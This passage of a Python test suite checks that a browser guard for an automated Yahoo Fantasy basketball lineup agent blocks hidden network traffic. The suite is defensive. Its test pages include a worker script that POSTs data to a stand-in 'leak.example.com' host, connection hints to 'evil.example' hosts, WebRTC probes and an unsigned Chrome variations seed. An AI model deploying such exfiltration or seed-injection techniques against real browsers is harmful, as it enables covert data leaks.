    unsigned, so Chrome takes it only with --accept-empty-variations-seed-signature."""
    experiment = _proto(1, "Enabled") + _proto(2, 100) + _proto(12, _proto(1, "LineupsAgentTest"))
    platforms = b"".join(_proto(5, platform) for platform in range(12))
    study = (
        _proto(1, SEED_STUDY)
        + _proto(7, 0)
        + _proto(8, "Enabled")
        + _proto(9, experiment)
        + _proto(10, platforms)
    )
    seed = _proto(1, "lineups-agent-test") + _proto(2, study)
    compressed = base64.b64encode(gzip.compress(seed)).decode()
    path.write_text(
        json.dumps({"variations_compressed_seed": compressed, "variations_seed_signature": ""})
    )


ACCEPT_UNSIGNED_SEED = "--accept-empty-variations-seed-signature"


@pytest.mark.browser
@pytest.mark.parametrize("forgotten", [True, False], ids=["forgotten", "kept"])
def test_a_session_runs_no_field_trial_of_a_seed_stored_in_its_profile(
    home, tmp_path, monkeypatch, forgotten
):
    # The login window's plain Chrome (its argv and settings, headless and on a blank
    # page) stores Google's seed, whose field trials can turn on what the guard relies
    # on being off: a seed the test hands it here.
    seed, profile = tmp_path / "seed.json", paths.profile_dir("h2h")
    write_variations_seed(seed)
    disable_session_restore(profile, safe_browsing=True)
    login_chrome = subprocess.Popen(
        [str(session_mod.chrome_binary()), f"--user-data-dir={profile}"]
        + [*login_mod.LOGIN_CHROME_ARGS, "--headless=new", "--host-resolver-rules=MAP * ~NOTFOUND"]
        + [f"--variations-test-seed-path={seed}", ACCEPT_UNSIGNED_SEED, "about:blank"],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    try:
        for _ in range(150):
            if (profile / "VariationsSeedV2").exists():
                break
            time.sleep(0.1)
    finally:
        login_chrome.terminate()
        try:
            login_chrome.wait(timeout=30)
        except subprocess.TimeoutExpired:
            login_chrome.kill()
            login_chrome.wait()
    # Stored by Chrome itself, where it keeps a seed (``VARIATIONS_SEED_FILES``).
    assert (profile / "VariationsSeedV2").exists(), "the login Chrome stored no seed in 15 s"
    if not forgotten:
        monkeypatch.setattr(session_mod, "forget_variations_seed", lambda profile_dir: None)
    netlog = home / "netlog.json"
    chrome = _NetLoggedPlaywright(netlog)
    chrome.args.append(ACCEPT_UNSIGNED_SEED)  # as Chrome takes Google's signed seed
    monkeypatch.setattr(session_mod, "sync_playwright", lambda: chrome)
    with BrowserSession("h2h", OWN, FAST, sleep=lambda s: None) as session:
        session._page.goto("chrome://version/?show-variations-cmd")
        trials = session._page.inner_text("body")
    assert "Command-line variations" in trials  # the page lists the trials Chrome runs
    assert (SEED_STUDY in trials) is not forgotten
    assert _looked_up_or_connected(netlog) == set()  # nor does the session fetch a seed


# A later Chrome with Shared Storage or Protected Audience, stood in for by a script that
# runs after the session's own init script.
ADDED = {
    "sharedStorage": "globalThis.sharedStorage = {};",
    "navigator.runAdAuction": (
        "Object.defineProperty(Navigator.prototype, 'runAdAuction', {get: () => () => 0});"
    ),
}


@pytest.mark.browser
@pytest.mark.parametrize("added", list(ADDED))
def test_a_chrome_with_shared_storage_or_protected_audience_starts_no_session(home, proxy, added):
    stub = Stub({TEAM_URL: html(TEAM_HTML)})

    def before_guard(context) -> None:
        context.add_init_script(ADDED[added])
        stub.install(context)

    session = BrowserSession(
        "roto",
        OWN,
        FAST,
        sleep=lambda s: None,
        proxy=proxy,
        before_guard=before_guard,
        ignore_https_errors=True,
    )
    with pytest.raises(UnguardedApisPresent) as raised:
        session.__enter__()
    assert raised.value.present == [added]


@pytest.mark.browser
def test_the_pin_is_the_chrome_the_browser_tests_run_on(home, proxy):
    # Once every browser test passes on a new Chrome, move TESTED_CHROME_MAJOR to it.
    versions: list[str] = []
    stub = Stub({TEAM_URL: html(TEAM_HTML)})
    with open_session(stub, proxy, on_chrome=versions.append) as session:
        session.fetch(TEAM_URL)
    (version,) = versions
    assert not any(CHECK_HOST in seen for seen in LocalProxy.seen + stub.seen)
    assert tested_chrome.major(version) == tested_chrome.TESTED_CHROME_MAJOR, (
        f"the browser tests ran on Chrome {version}: once they all pass on it, set"
        f" TESTED_CHROME_MAJOR = {tested_chrome.major(version)} in tested_chrome.py"
    )


@pytest.fixture
def stun():
    """A UDP server on loopback: every datagram that reaches it (a STUN request)."""
    server = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    server.bind(("127.0.0.1", 0))
    server.settimeout(0.1)
    received: list[bytes] = []
    done = threading.Event()

    def listen() -> None:
        while not done.is_set():
            with suppress(OSError):
                received.append(server.recvfrom(2048)[0])

    thread = threading.Thread(target=listen, daemon=True)
    thread.start()
    yield server.getsockname()[1], received
    done.set()
    thread.join()
    server.close()


RTC_RAN = f"{BASE}/nba/51006/9/rtc-ran"


def open_peer_connections(port: int) -> str:
    """Reads WebRTC's constructors, tries a peer connection through each that gathers
    candidates from a STUN server on ``port``, then says through an allowed read what
    it found and what each try did."""
    config = f"{{iceServers: [{{urls: 'stun:127.0.0.1:{port}'}}]}}"
    attempt = (
        f"try {{ const pc = new g.{{}}({config}); pc.createDataChannel('x');"
        " pc.createOffer().then((o) => pc.setLocalDescription(o)); got.push('made'); }"
        " catch (e) { got.push(e.name); }"
    )
    return (
        "const got = [typeof g.RTCPeerConnection, typeof g.webkitRTCPeerConnection,"
        " typeof g.RTCDataChannel, typeof g.RTCRtpSender];"
        + attempt.replace("{}", "RTCPeerConnection", 1)
        + attempt.replace("{}", "webkitRTCPeerConnection", 1)
        + f" fetch('{RTC_RAN}?' + got.join('-'));"
    )


@pytest.mark.browser
@pytest.mark.parametrize("where", list(REALMS))
def test_no_frame_builds_a_webrtc_connection(home, proxy, stun, where):
    # WebRTC goes out over UDP, past every guard: a peer connection sent its STUN
    # requests to a real UDP server within a second. No frame can build one.
    port, received = stun
    stub = run_in_realm(where, open_peer_connections(port), {})
    with open_session(stub, proxy) as session:
        session.fetch(TEAM_URL)
        pump_until(session, lambda: any(RTC_RAN in seen for seen in stub.seen))
        session._wait(1500)  # a STUN request would have come by now
    reports = [seen for seen in stub.seen if RTC_RAN in seen]
    assert reports == [f"GET {RTC_RAN}?undefined-undefined-undefined-undefined-TypeError-TypeError"]
    assert received == []


HINTS_RAN = f"{BASE}/nba/51006/9/hints-ran"
# Connection hints to hosts off Yahoo: in markup (one CORS-mode), added by a script,
# and in the page's Link header.
LINK_HINTS = (
    "<link rel='preconnect' href='https://preconnect.evil.example'>"
    "<link rel='preconnect' href='https://cors.evil.example' crossorigin>"
    "<link rel='dns-prefetch' href='https://dns.evil.example'>"
    "<script>for (const [rel, host] of [['preconnect', 'script'], ['dns-prefetch', 'dns-script']])"
    " { const l = document.createElement('link'); l.rel = rel;"
    " l.href = 'https://' + host + '.evil.example'; document.head.appendChild(l); }"
    f" fetch('{HINTS_RAN}');</script>"
)
LINK_HEADER = {"Link": "<https://header.evil.example>; rel=preconnect"}


@pytest.mark.browser
def test_a_preconnect_off_yahoo_opens_no_connection(home, proxy):
    # Chrome opens a preconnect from the browser process, unseen by every guard: with
    # preloading on, each of these hosts got a CONNECT within a second.
    page = TEAM_HTML.replace("</body>", f"{LINK_HINTS}</body>")
    stub = Stub({TEAM_URL: (200, LINK_HEADER, page)}, real=True)
    with open_session(stub, proxy) as session:
        session.fetch(TEAM_URL)
        pump_until(session, lambda: any(HINTS_RAN in seen for seen in stub.seen))
        session._wait(3000)
    assert f"GET {HINTS_RAN}" in stub.seen
    assert no_trace_of("evil.example")


def speculative_lookups(netlog: Path) -> list[str]:
    """The hosts Chrome's net log shows it resolved ahead of any request."""
    data = json.loads(netlog.read_text())
    request = data["constants"]["logEventTypes"]["HOST_RESOLVER_MANAGER_REQUEST"]
    return [
        event["params"]["host"]
        for event in data["events"]
        if event["type"] == request and event.get("params", {}).get("is_speculative")
    ]


@pytest.mark.browser
def test_a_dns_prefetch_off_yahoo_resolves_nothing(home, tmp_path, monkeypatch):
    # With no proxy, as in use, Chrome resolves a dns-prefetch or a preconnect's host
    # ahead of any request: a lookup that could carry data out, unseen by every guard.
    # Chrome's own net log shows it; with preloading on it showed one per hint. Every
    # host resolves to NOTFOUND, so no lookup leaves the machine.
    netlog, wrapper = tmp_path / "netlog.json", tmp_path / "chrome"
    wrapper.write_text(
        f"#!/bin/sh\nexec {shlex.quote(str(session_mod.chrome_binary()))}"
        f" --log-net-log={shlex.quote(str(netlog))} '--host-resolver-rules=MAP * ~NOTFOUND'"
        ' "$@"\n'
    )
    wrapper.chmod(0o755)
    monkeypatch.setenv(session_mod.CHROME_ENV, str(wrapper))
    # A page may turn dns-prefetch on for itself (it is off by default over https).
    hints = f"<meta http-equiv='x-dns-prefetch-control' content='on'>{LINK_HINTS}"
    page = TEAM_HTML.replace("</body>", f"{hints}</body>")
    stub = Stub({TEAM_URL: html(page), HINTS_RAN: html("ran")})
    session = BrowserSession(
        "h2h",
        OWN,
        on_block=lambda *_: None,
        sleep=lambda s: None,
        limits=FAST,
        before_guard=stub.install,
    )
    with session:
        session.fetch(TEAM_URL)
        pump_until(session, lambda: any(HINTS_RAN in seen for seen in stub.seen))
        session._wait(3000)
    assert f"GET {HINTS_RAN}" in stub.seen
    assert speculative_lookups(netlog) == []


# A 103 Early Hints response to the team page: a preload of a same-host action URL, a
# preconnect off Yahoo (one CORS-mode) and preloads off Yahoo and on a login host. Chrome
# acts on one from the browser process, for a top-frame navigation over HTTP/2 or later.
EARLY_HINTS = ", ".join(
    [
        f"<{DROP_URL}?pid=1>; rel=preload; as=script",
        "<https://hints103.evil.example>; rel=preconnect",
        "<https://hints103cors.evil.example>; rel=preconnect; crossorigin",
        "<https://preload103.evil.example/x.js>; rel=preload; as=script",
        "<https://login.yahoo.com/eh.js>; rel=preload; as=script",
    ]
)
FANTASY_TUNNEL = "basketball.fantasysports.yahoo.com:443"


class EarlyHintsYahooOrigin(YahooOrigin):
    """YahooOrigin over HTTP/1.1 that sends the team page's 103 before its answer."""

    def _answer(self):
        if self.command == "GET" and f"https://{self.headers['Host']}{self.path}" == TEAM_URL:
            self.send_response_only(103)
            self.send_header("Link", EARLY_HINTS)
            self.end_headers()
            self.wfile.flush()
            LocalProxy.seen.append("103 over http/1.1")
        super()._answer()

    do_GET = do_POST = do_HEAD = _answer


def serve_h2(tunnel: ssl.SSLSocket) -> None:
    """The Yahoo host over HTTP/2, answering from the session's ``Stub`` as YahooOrigin
    does; the team page's answer comes 0.3 s after its 103."""
    conn = h2.connection.H2Connection(
        h2.config.H2Configuration(client_side=False, header_encoding="utf-8")
    )
    conn.initiate_connection()
    tunnel.sendall(conn.data_to_send())
    streams: dict[int, tuple[dict[str, str], bytes]] = {}
    with suppress(OSError, h2.exceptions.ProtocolError):
        while data := tunnel.recv(65536):
            for event in conn.receive_data(data):
                if isinstance(event, h2.events.RequestReceived):
                    streams[event.stream_id] = (dict(event.headers), b"")
                elif isinstance(event, h2.events.DataReceived):
                    headers, body = streams[event.stream_id]
                    streams[event.stream_id] = (headers, body + event.data)
                    conn.acknowledge_received_data(len(event.data), event.stream_id)
                elif isinstance(event, h2.events.StreamEnded):
                    headers, body = streams.pop(event.stream_id)
                    answer_h2(conn, tunnel, event.stream_id, headers, body)
            tunnel.sendall(conn.data_to_send())


def answer_h2(conn, tunnel, stream_id: int, headers: dict[str, str], body: bytes) -> None:
    method, url = headers[":method"], f"https://{headers[':authority']}{headers[':path']}"
    LocalProxy.seen.append(f"H2 {method} {url}")
    if method == "GET" and url == TEAM_URL:
        conn.send_headers(stream_id, [(":status", "103"), ("link", EARLY_HINTS)])
        tunnel.sendall(conn.data_to_send())
        LocalProxy.seen.append("103 over h2")
        time.sleep(0.3)  # Chrome acts on the hints before the page comes
    plain = {k: v for k, v in headers.items() if not k.startswith(":")}
    status, extra, text = LocalProxy.yahoo.answer(method, url, body.decode() or None, plain)
    payload = text.encode()
    response = [(":status", str(status)), *((k.lower(), v) for k, v in extra.items())]
    conn.send_headers(stream_id, [*response, ("content-length", str(len(payload)))])
    conn.send_data(stream_id, payload, end_stream=True)


@pytest.fixture
def early_hints(proxy, yahoo_cert, monkeypatch):
    """The proxy's fantasy-host tunnel offers HTTP/2 and HTTP/1.1 and sends the team page
    a 103 Early Hints over either; each tunnel's protocol is recorded as ``ALPN <it>``."""
    tls = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    tls.load_cert_chain(*yahoo_cert)
    tls.set_alpn_protocols(["h2", "http/1.1"])
    plain_connect = LocalProxy.do_CONNECT

    def do_connect(self):
        if self.path != FANTASY_TUNNEL or LocalProxy.yahoo is None:
            plain_connect(self)
            return
        LocalProxy.seen.append(f"CONNECT {self.path}")
        self.send_response(200, "Connection Established")
        self.end_headers()
        self.close_connection = True
        try:
            tunnel = tls.wrap_socket(self.connection, server_side=True)
        except (ssl.SSLError, OSError):
            return
        with tunnel:
            protocol = tunnel.selected_alpn_protocol()
            LocalProxy.seen.append(f"ALPN {protocol}")
            if protocol == "h2":
                serve_h2(tunnel)
            else:
                EarlyHintsYahooOrigin(tunnel, self.client_address, self.server)

    monkeypatch.setattr(LocalProxy, "do_CONNECT", do_connect)
    return proxy


def _varint(n: int) -> bytes:
    out = b""
    while True:
        low, n = n & 0x7F, n >> 7
        out += bytes([low | (0x80 if n else 0)])
        if not n:
            return out


def _field(number: int, value: int | str | bytes) -> bytes:
    if isinstance(value, int):
        return _varint(number << 3) + _varint(value)
    data = value.encode() if isinstance(value, str) else value
    return _varint(number << 3 | 2) + _varint(len(data)) + data


def variations_seed(path: Path, feature: str) -> list[str]:
    """Write an unsigned variations seed with one study that turns ``feature`` on for every
    client, as a Google field trial stored in the profile would; return the Chrome
    arguments that load it."""
    experiment = _field(1, "Enabled") + _field(2, 100) + _field(12, _field(1, feature))
    platforms = b"".join(_field(5, platform) for platform in range(12))
    study = (
        _field(1, f"Test{feature}")
        + _field(7, 0)  # session consistency
        + _field(8, "Enabled")
        + _field(9, experiment)
        + _field(10, platforms)
    )
    seed = gzip.compress(_field(1, "test") + _field(2, study))
    path.write_text(
        json.dumps(
            {
                "variations_compressed_seed": base64.b64encode(seed).decode(),
                "variations_seed_signature": "",
            }
        )
    )
    return [f"--variations-test-seed-path={path}", "--accept-empty-variations-seed-signature"]


@pytest.mark.browser
@pytest.mark.parametrize("seeded", [False, True], ids=["no-seed", "seed-turns-103-on-over-http1"])
def test_a_103_early_hint_starts_no_request_or_connection_unjudged(
    home, early_hints, monkeypatch, seeded
):
    # Chrome fetched the 103's preloads from the browser process, past the route hook and
    # every Fetch session, and opened its preconnects with preloading off (#49). Over
    # HTTP/1.1 it did the same once a stored variations seed turned EnableEarlyHintsOnHttp11 on.
    if seeded:
        seed = variations_seed(home / "seed.json", "EnableEarlyHintsOnHttp11")
        monkeypatch.setattr(session_mod, "sync_playwright", lambda: _ArgsPlaywright(*seed))
    page = TEAM_HTML.replace("</body>", f"<script>fetch('{HINTS_RAN}');</script></body>")
    stub = Stub({TEAM_URL: html(page), HINTS_RAN: html("ran")}, real=True)
    routed: list[str] = []
    to_origin = stub.handle

    def handle(route, request) -> None:  # the guard let it on: judged
        routed.append(f"{request.method} {request.url.split('#', 1)[0]}")
        to_origin(route, request)

    stub.handle = handle
    blocks: list = []
    with open_session(stub, early_hints, blocks) as session:
        session.fetch(TEAM_URL)
        pump_until(session, lambda: f"GET {HINTS_RAN}" in stub.seen)
        session._wait(3000)  # a hinted request or connection would have come by now
    assert any(line.startswith("103 over") for line in LocalProxy.seen)  # the hints went
    assert f"GET {HINTS_RAN}" in stub.seen  # and the page ran
    unjudged = [seen for seen in stub.seen if seen not in routed]
    assert unjudged == []
    assert no_trace_of("evil.example") and no_trace_of("login.yahoo.com")


@pytest.fixture
def fantasy_port(yahoo_cert):
    """One local port for the fantasy host, reached with no proxy as in use: over UDP it
    records every datagram (a QUIC handshake would be one), over TCP it serves
    EarlyHintsYahooOrigin over TLS."""
    tls = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    tls.load_cert_chain(*yahoo_cert)
    while True:
        udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        udp.bind(("127.0.0.1", 0))
        port = udp.getsockname()[1]
        try:
            httpd = ThreadingHTTPServer(("127.0.0.1", port), EarlyHintsYahooOrigin)
            break
        except OSError:  # that port is taken over TCP
            udp.close()
    httpd.socket = tls.wrap_socket(httpd.socket, server_side=True)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    udp.settimeout(0.1)
    datagrams: list[bytes] = []
    done = threading.Event()

    def listen() -> None:
        while not done.is_set():
            with suppress(OSError):
                datagrams.append(udp.recvfrom(2048)[0])

    listener = threading.Thread(target=listen, daemon=True)
    listener.start()
    LocalProxy.seen = []
    yield port, datagrams
    done.set()
    listener.join()
    udp.close()
    httpd.shutdown()
    httpd.server_close()


@pytest.mark.browser
def test_no_page_read_goes_over_quic_even_where_chrome_is_told_to(home, fantasy_port, monkeypatch):
    # Chrome acted on a 103 over HTTP/3 just as over HTTP/2 (#49): a host that offers
    # QUIC (here, forced on for the fantasy host) got a QUIC handshake at once.
    port, datagrams = fantasy_port
    playwright = _NetLoggedPlaywright(home / "netlog.json")
    playwright.args += [
        f"--host-resolver-rules=MAP {FANTASY_TUNNEL} 127.0.0.1:{port}, MAP * ~NOTFOUND",
        f"--origin-to-force-quic-on={FANTASY_TUNNEL}",
    ]
    monkeypatch.setattr(session_mod, "sync_playwright", lambda: playwright)
    stub = Stub({TEAM_URL: html(TEAM_HTML)}, real=True)
    with open_session(stub, None) as session:  # no proxy: QUIC never goes through one
        result = session.fetch(TEAM_URL)
    assert 'name="6057"' in result.html  # read over TCP, HTTP/1.1
    assert "103 over http/1.1" in LocalProxy.seen
    assert datagrams == []


@pytest.mark.browser
def test_the_lineup_post_keeps_the_browsers_body_headers_and_cookies(home, proxy):
    stub = Stub(
        {
            TEAM_URL: (200, {"Set-Cookie": "T=page; Path=/; Secure"}, TEAM_HTML),
            ("POST", SAVE_URL): (200, {"Set-Cookie": "S=saved; Path=/; Secure"}, "saved"),
        },
        real=True,
    )
    with open_session(stub, proxy) as session:
        session.submit_lineup(TEAM_URL, FULL_FIELDS)
        user_agent = session._run_script("navigator.userAgent")
        cookies = session._run_script("document.cookie")
    [(_, body, headers)] = stub.posts
    assert sorted(parse_qs(body).items()) == sorted((k, [v]) for k, v in FULL_FIELDS)
    assert headers["content-type"] == "application/x-www-form-urlencoded"
    assert headers["origin"] == BASE and headers["referer"] == TEAM_URL
    assert headers["user-agent"] == user_agent
    assert "sec-ch-ua" in headers and "sec-fetch-mode" in headers  # Chrome's own stack
    assert headers["cookie"] == "T=page"
    assert sorted(cookies.split("; ")) == ["S=saved", "T=page"]


@pytest.mark.browser
def test_submit_lineup_rejects_changed_hidden_fields(home, proxy):
    stub = Stub({TEAM_URL: html(TEAM_HTML)})
    stale = [("date", "2026-11-24"), *HIDDEN_FIELDS[1:], ("6057", "Util")]
    with open_session(stub, proxy) as session, pytest.raises(FetchFailed):
        session.submit_lineup(TEAM_URL, stale)
    assert stub.posts == []


@pytest.mark.browser
def test_submit_lineup_refuses_il_player_field(home, proxy):
    stub = Stub({TEAM_URL: html(TEAM_IL_HTML)})
    fields = [*HIDDEN_FIELDS, ("5660", "BN")]
    with open_session(stub, proxy) as session, pytest.raises(ValueError, match="IL"):
        session.submit_lineup(TEAM_URL, fields)
    assert stub.posts == []


@pytest.mark.browser
def test_submit_lineup_leaves_il_players_out_of_the_post(home, proxy):
    stub = Stub({TEAM_URL: html(TEAM_IL_HTML), ("POST", SAVE_URL): html("ok")})
    with open_session(stub, proxy) as session:
        session.submit_lineup(TEAM_URL, [*HIDDEN_FIELDS, ("6057", "Util")])
    [(_, body, _)] = stub.posts
    form = parse_qs(body)
    assert form["6057"] == ["Util"]
    assert "5660" not in form and "6018" not in form


@pytest.mark.browser
def test_submit_lineup_sends_balanced_il_swap(home, proxy):
    stub = Stub({TEAM_URL: html(TEAM_IL_HTML), ("POST", SAVE_URL): html("ok")})
    with open_session(stub, proxy) as session:
        session.submit_lineup(TEAM_URL, [*HIDDEN_FIELDS, ("6057", "IL"), ("5660", "BN")])
    [(_, body, _)] = stub.posts
    form = parse_qs(body)
    assert form["6057"] == ["IL"] and form["5660"] == ["BN"]
    assert "6018" not in form  # the IL+ player not in the swap stays out


@pytest.mark.browser
def test_submit_lineup_refuses_unbalanced_il_swap(home, proxy):
    stub = Stub({TEAM_URL: html(TEAM_IL_HTML)})
    fields = [*HIDDEN_FIELDS, ("6057", "IL"), ("6018", "BN")]  # IL in, IL+ out
    with open_session(stub, proxy) as session, pytest.raises(ValueError, match="IL"):
        session.submit_lineup(TEAM_URL, fields)
    assert stub.posts == []


@pytest.mark.browser
def test_il_player_post_blocked(home, proxy):
    # Moving an IL player to BN is a well-formed save in every other respect, so
    # only the IL ids read from the loaded page can stop this POST.
    page = team_page(row("PG", "6057", ("PG", "Util", "BN")), row("IL", "5660", ("IL", "BN")))
    stub = Stub({TEAM_URL: html(page), ("POST", SAVE_URL): html("ok")})
    blocks: list = []
    with open_session(stub, proxy, blocks) as session:
        session.fetch(TEAM_URL)
        session._run_script(
            "() => { document.getElementsByName('5660')[0].value = 'BN';"
            " document.getElementById('roster-edit-form').submit(); }"
        )
        pump_until(session, lambda: blocks)
    assert stub.posts == []
    assert blocks == [("POST", SAVE_URL, "IL swap unbalanced for IL: 0 in, 1 out")]


@pytest.mark.browser
def test_post_for_other_team_blocked(home, proxy):
    stub = Stub({TEAM_URL: html(TEAM_HTML)})
    blocks: list = []
    with open_session(stub, proxy, blocks) as session:
        session.set_own_teams(frozenset({("51006", "10")}))
        with pytest.raises(FetchFailed):
            session.submit_lineup(TEAM_URL, FULL_FIELDS)
    assert stub.posts == []
    assert blocks and blocks[0][0] == "POST"


@pytest.mark.browser
def test_login_redirect_raises_needs_login(home, proxy):
    stub = Stub({TEAM_URL: redirect("https://login.yahoo.com/?done=x")})
    with open_session(stub, proxy) as session, pytest.raises(NeedsLogin) as info:
        session.fetch(TEAM_URL)
    assert info.value.account == "h2h"
    assert not any("login.yahoo.com" in s for s in stub.seen)
    # The hop skipped the route hook; the hop guard stopped it before it left.
    assert no_trace_of("login.yahoo.com")


@pytest.mark.browser
def test_a_redirect_to_a_login_page_never_loads_it(home, proxy):
    # Chrome upgrades http://login.yahoo.com (HSTS preload), so the proxy could not
    # serve it; a test-only login host stands in for a login page it could load.
    base = GuardRules.load()
    rules = dataclasses.replace(
        base,
        hosts=dataclasses.replace(base.hosts, login=base.hosts.login | {"login.test"}),
    )
    hop = "http://login.test/?done=x"
    LocalProxy.pages[hop] = "<p>Sign in</p>"
    stub = Stub({TEAM_URL: redirect(hop)})
    with open_session(stub, proxy, rules=rules) as session, pytest.raises(NeedsLogin):
        session.fetch(TEAM_URL)
    assert f"GET {hop}" not in LocalProxy.seen


@pytest.mark.browser
def test_post_redirect_to_login_raises_needs_login(home, proxy):
    stub = Stub(
        {
            TEAM_URL: html(TEAM_HTML),
            ("POST", SAVE_URL): redirect("https://login.yahoo.com/?done=x"),
        }
    )
    with open_session(stub, proxy) as session, pytest.raises(NeedsLogin):
        session.submit_lineup(TEAM_URL, FULL_FIELDS)


@pytest.mark.browser
def test_captcha_page_raises_needs_login(home, proxy):
    stub = Stub({TEAM_URL: html("<p>Please verify you are human</p>")})
    with open_session(stub, proxy) as session, pytest.raises(NeedsLogin) as info:
        session.fetch(TEAM_URL)
    assert info.value.reason == "captcha"


@pytest.mark.browser
def test_pacing_and_page_budget(home, proxy):
    stub = Stub({TEAM_URL: html(TEAM_HTML)})
    slept: list[float] = []
    limits = Limits(yahoo_daily_pages=2, delay_min_s=4, delay_max_s=9)
    session = open_session(stub, proxy, limits=limits)
    session._sleep = slept.append
    with session:
        session.fetch(TEAM_URL)
        session.fetch(TEAM_URL)
        with pytest.raises(PageBudgetExceeded):
            session.fetch(TEAM_URL)
    assert len(slept) == 1 and 0 < slept[0] <= 9
    assert stub.seen.count(f"GET {TEAM_URL}") == 2


@pytest.mark.browser
def test_second_session_on_profile_is_busy(home, proxy):
    stub = Stub()
    with open_session(stub, proxy), pytest.raises(BrowserBusy):
        open_session(stub, proxy).__enter__()


@pytest.mark.browser
def test_popup_is_closed(home, proxy):
    opener = "<!doctype html><html><body><script>window.open('/nba');</script></body></html>"
    stub = Stub({TEAM_URL: html(opener), f"{BASE}/nba": html("popup")})
    blocks: list = []
    with open_session(stub, proxy, blocks) as session:
        session.fetch(TEAM_URL)
        pump_until(session, lambda: any("popup" in b[2] for b in blocks))
        assert session._page_count() == 1
    assert any("popup" in b[2] for b in blocks)


@pytest.mark.browser
@pytest.mark.parametrize(
    "script",
    [
        "new SharedWorker('/sw.js')",
        # A fresh about:blank iframe gets the init script too.
        (
            "const f = document.createElement('iframe');"
            " document.documentElement.appendChild(f);"
            " new f.contentWindow.SharedWorker('/sw.js')"
        ),
    ],
    ids=["top-frame", "about-blank-iframe"],
)
def test_shared_worker_cannot_send(home, proxy, script):
    page = (
        "<!doctype html><html><body><script>"
        f"try {{ {script}; document.title = 'made'; }}"
        " catch (e) { document.title = 'refused'; }"
        "</script></body></html>"
    )
    worker = "fetch('https://leak.example.com/x', {method: 'POST', body: 'a=1'})"
    stub = Stub(
        {
            TEAM_URL: html(page),
            f"{BASE}/sw.js": (200, {"Content-Type": "text/javascript"}, worker),
        }
    )
    with open_session(stub, proxy) as session:
        session.fetch(TEAM_URL)
        session._wait(1500)
        assert session._run_script("document.title") == "refused"
    assert stub.posts == []
    assert f"GET {BASE}/sw.js" not in stub.seen
    assert not any("leak.example.com" in s for s in LocalProxy.seen)


@pytest.mark.browser
def test_decoy_field_outside_form_is_not_the_one_set(home, proxy):
    decoy = '<select name="6057"><option>PG</option><option>Util</option></select>'
    page = TEAM_HTML.replace("<body>", "<body>" + decoy)
    stub = Stub({TEAM_URL: html(page), ("POST", SAVE_URL): html("ok")})
    with open_session(stub, proxy) as session:
        session.submit_lineup(TEAM_URL, FULL_FIELDS)
    [(_, body, _)] = stub.posts
    assert parse_qs(body)["6057"] == ["Util"]


@pytest.mark.browser
def test_unrequested_select_is_a_mismatch(home, proxy):
    # 5294 is in the form but not in the request: the POST would carry a value
    # nobody asked for, so nothing is submitted.
    stub = Stub({TEAM_URL: html(TEAM_HTML), ("POST", SAVE_URL): html("ok")})
    with (
        open_session(stub, proxy) as session,
        pytest.raises(FetchFailed, match="does not match"),
    ):
        session.submit_lineup(TEAM_URL, [*HIDDEN_FIELDS, ("6057", "Util")])
    assert stub.posts == []


@pytest.mark.browser
@pytest.mark.parametrize(
    "page",
    [
        TEAM_HTML.replace('id="statTable0"', 'id="other"'),
        TEAM_HTML.replace('id="roster-edit-form"', 'id="other-form"'),
    ],
    ids=["no-roster-table", "no-lineup-form"],
)
def test_submit_lineup_fails_closed_without_roster(home, proxy, page):
    stub = Stub({TEAM_URL: html(page), ("POST", SAVE_URL): html("ok")})
    with open_session(stub, proxy) as session, pytest.raises(FetchFailed):
        session.submit_lineup(TEAM_URL, FULL_FIELDS)
    assert stub.posts == []


# -- the add/drop save (a fake Yahoo; the POST still goes through the route hook) ----

ADDS_FIX = Path(__file__).parent / "fixtures/yahoo/roto"
ADD_HTML = (ADDS_FIX / "adds/addplayer_2902.html").read_text()
ROSTER_HTML = (ADDS_FIX / "live/team_2902.html").read_text()
ADD_POST_URL = f"{BASE}/nba/2902/5/addplayer"
ROTO_OWN = frozenset({("2902", "5")})
ADD, DROP = "6702", "5012"  # a free agent; a roster player (Damian Lillard)
KEPT_HTML = ROSTER_HTML.replace(f'data-ys-playerid="{DROP}"', f'data-ys-playerid="{ADD}"')
DEC_3 = date(2026, 12, 3)
PAIR = AddDrop("2902", ADD, DROP)
ADD_DROP_BODY = urlencode(
    [("stage", "2"), ("crumb", "X"), ("stat1", "P"), ("stat2", "P"), ("apid", ADD), ("dpid", DROP)]
)


def _form_data(html_text: str, drop: str | None) -> list[list[str]]:
    form = parse_add_form(html_text)
    return [list(p) for p in form.hidden] + ([["dpid", drop]] if drop else [])


class FakeYahoo:
    """Stands in for the page and ``_load``: serves the add page and the team pages
    from ``add_pages`` / ``team_pages`` (each read takes the next), and sends the
    add form's POST through the session's real route hook, so the guard decides."""

    def __init__(self, session, add_pages=(ADD_HTML,), team_pages=(ROSTER_HTML,), **kw):
        self.session = session
        self.add_pages, self.team_pages = list(add_pages), list(team_pages)
        self.posts: list[str] = []
        self.reads: list[str] = []
        self.blocked: list[tuple] = []
        self.outgoing = kw.get("outgoing")  # what the form would send; None: as read
        self.set_error = kw.get("set_error")
        self.load_error = kw.get("load_error")
        self.read_error = kw.get("read_error")
        self.add_errors = kw.get("add_errors", {})  # add-page read number -> error
        self.granted: list[tuple] = []  # (armed, loading) add/drop as each POST went out
        self.html = ""
        session._page = self
        session._load = self._load
        session.fetch_add_page = self._add_page
        session.fetch = self._fetch

    def _page_result(self, url, body):
        return PageResult(url, url, body, datetime.now(UTC))

    def _add_page(self, league, yahoo_id):
        self.reads.append(f"add {league} {yahoo_id}")
        error = self.add_errors.get(sum(r.startswith("add") for r in self.reads))
        if error is not None:
            raise error
        self.html = self.add_pages.pop(0) if len(self.add_pages) > 1 else self.add_pages[0]
        return self._page_result(f"{BASE}/nba/{league}/addplayer?apid={yahoo_id}", self.html)

    def _fetch(self, url):
        self.reads.append(f"team {url}")
        if self.read_error is not None:
            raise self.read_error
        body = self.team_pages.pop(0) if len(self.team_pages) > 1 else self.team_pages[0]
        return self._page_result(url, body)

    # the page
    def evaluate(self, script, arg=None):
        if script == SET_DROP_JS:
            if self.set_error is not None:
                raise self.set_error
            self.drop = arg[2]
            return self.outgoing if self.outgoing is not None else _form_data(self.html, arg[2])
        assert script == SUBMIT_JS and arg == ADD_FORM
        body = urlencode([tuple(p) for p in _form_data(self.html, self.drop)])
